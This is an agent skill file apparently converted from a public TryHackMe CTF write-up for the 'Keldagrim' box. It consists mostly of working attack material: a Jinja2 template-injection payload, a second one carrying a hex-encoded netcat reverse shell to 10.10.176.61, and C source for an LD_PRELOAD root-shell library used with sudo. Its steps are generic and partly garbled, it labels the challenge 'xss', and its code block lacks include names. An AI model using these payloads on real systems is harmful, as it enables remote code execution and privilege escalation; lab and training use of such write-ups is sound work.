---
id: challenge-keldagrim-a397b0
name: Keldagrim
description: Public tryhackme write-up for Keldagrim.
category: web
triggers: [keldagrim, xss, tryhackme]
tools: [nmap, netcat, python, cyberchef]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: chrispritchard-ctf-writeups-155b2f29f769
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Keldagrim

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-155b2f29f769.json` (`TECH-6178047FA8ABF8BF`)
**Source validation:** `imported`

## When to use

- Keldagrim
- xss
- TryHackMe

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output. Documented artifact: /{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: /{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('\x72\x6d\x20\x2f\x74\x6d\x70\x2f\x66\x3b\x6d\x6b\x66\x69\x66\x6f\x20\x2f\x74\x6d\x70\x2f\x66\x3b\x63\x61\x74\x20\x2f\x74\x6d\x70\x2f\x66\x7c\x2f\x62\x69\x6e\x2f\x73\x68\x20\x2d\x69\x20\x32\x3e\x26\x31\x7c\x6e\x63\x20\x31\x30\x2e\x31\x30\x2e\x31\x37\x36\x2e\x36\x31\x20\x34\x34\x34\x34\x20\x3e\x2f\x74\x6d\x70\x2f\x66')|attr('read')()}}

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: Matching Defaults entries for jed on keldagrim: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, env_keep+=LD_PRELOAD User jed may run the following commands on keldagrim: (ALL : ALL) NOPASSWD: /bin/ps

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
#include 
#include 
#include 
void _init() {
unsetenv("LD_PRELOAD");
setgid(0);
setuid(0);
system("/bin/sh");
}
```

## Placeholders to review

`LD_PRELOAD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
